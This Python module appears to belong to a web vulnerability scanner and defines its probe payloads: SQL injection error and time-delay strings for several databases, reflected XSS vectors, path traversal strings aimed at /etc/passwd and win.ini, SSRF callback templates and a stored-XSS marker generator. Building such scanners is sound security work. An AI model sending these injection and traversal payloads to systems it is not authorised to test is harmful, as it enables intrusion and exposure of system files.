import uuid

# A centralized and organized structure for all scanner payloads.
PAYLOADS = {
    # Payloads designed to trigger a database error message.
    "sqli_error": [
        "'", 
        "\"", 
        "`", 
        "');", 
        "--", 
        " OR 1=1 --", 
        "' OR '1'='1"
    ],

    # Payloads designed to cause a time delay if the query is executed.
    # The delay is set to 10 seconds for a clear signal.
    "sqli_time": [
        "'; SELECT PG_SLEEP(10)--",                # PostgreSQL
        "' AND (SELECT 1 FROM (SELECT(SLEEP(10)))a)--", # MySQL/MariaDB
        "' OR BENCHMARK(20000000,MD5('1'))--",     # MySQL (CPU intensive alternative)
        "'; WAITFOR DELAY '0:0:10'--",             # SQL Server
        "' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',10);--" # Oracle
    ],

    # A variety of contexts to test for reflected Cross-Site Scripting.
    "xss": [
        "<script>alert('AwavsXSS')</script>",
        "<img src=x onerror=alert('AwavsXSS')>",
        "<svg/onload=alert('AwavsXSS')//>",
        "\" onmouseover=alert('AwavsXSS') \"",
        "' onmouseover=alert('AwavsXSS') '",
        "javascript:alert('AwavsXSS')",
        "<details/open/ontoggle=alert('AwavsXSS')>"
    ],

    # Payloads for testing path traversal vulnerabilities.
    "path_traversal": [
        "../../../../etc/passwd",
        "..\\..\\..\\..\\windows\\win.ini",
        "/etc/hosts"
    ],
    
    # Placeholder for OOB SSRF payloads. {oob_url} is replaced dynamically by the scanner.
    "ssrf": [
        "http://{oob_url}",
        "https://{oob_url}"
    ]
}

def generate_stored_xss_probe() -> str:
    """
    Generates a unique, non-executable probe for detecting Stored XSS.
    The probe is designed to be easily searchable in HTML content and is
    unlikely to be sanitized by basic filters.
    """
    # Using a simple but unique format that is unlikely to be escaped
    return f"AWAVS_STORED_XSS_PROBE_{uuid.uuid4().hex}"